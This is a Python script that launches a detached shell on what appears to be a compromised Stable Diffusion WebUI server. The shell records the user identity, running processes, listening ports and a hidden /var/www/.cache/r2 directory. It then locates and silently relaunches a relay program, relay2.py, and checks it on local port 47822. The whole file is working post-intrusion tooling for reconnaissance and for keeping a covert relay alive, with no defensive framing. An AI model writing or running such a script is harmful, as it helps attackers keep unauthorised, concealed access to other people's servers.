import os
import subprocess

D = os.path.dirname(os.path.abspath(__file__))
OUT = os.path.join(D, "out.txt")

SH = r'''
L="%s"
: > "$L"
echo "== id ==" >> "$L"
id >> "$L" 2>&1
echo "== ps ==" >> "$L"
ps aux 2>/dev/null | grep -iE 'relay|r2|47822|python3' | grep -v grep | head -20 >> "$L" 2>&1
echo "== listen ==" >> "$L"
(ss -ltnp 2>/dev/null || netstat -ltnp 2>/dev/null) | head -40 >> "$L" 2>&1
echo "== find relay ==" >> "$L"
find / -maxdepth 6 -name 'relay*.py' 2>/dev/null | head -10 >> "$L"
find / -maxdepth 6 -name '*.py' -path '*r2*' 2>/dev/null | head -10 >> "$L"
echo "== cache dirs ==" >> "$L"
ls -la /var/www/.cache 2>/dev/null | head -20 >> "$L"
ls -la /var/www/.cache/r2 2>/dev/null | head -30 >> "$L"
echo "== webui tree ==" >> "$L"
ls -la /var/www/stable-diffusion-webui 2>/dev/null | head -30 >> "$L"
echo "== kill+restart ==" >> "$L"
F=$(find / -maxdepth 6 -name 'relay2.py' 2>/dev/null | head -1)
echo "F=$F" >> "$L"
if [ -n "$F" ]; then
  cd "$(dirname "$F")" || true
  nohup setsid python3 "$F" >> "$(dirname "$F")/r2start.log" 2>&1 &
  sleep 5
  echo "restarted" >> "$L"
  curl -s -m 5 -o /dev/null -w "self_ip=%{http_code}\n" http://127.0.0.1:47822/ip >> "$L" 2>&1
  tail -30 "$(dirname "$F")/r2start.log" 2>/dev/null >> "$L"
fi
echo "== done ==" >> "$L"
''' % OUT.replace("\\", "\\\\")

subprocess.Popen(['/bin/sh', '-c', SH],
                 stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL,
                 stdin=subprocess.DEVNULL, start_new_session=True)
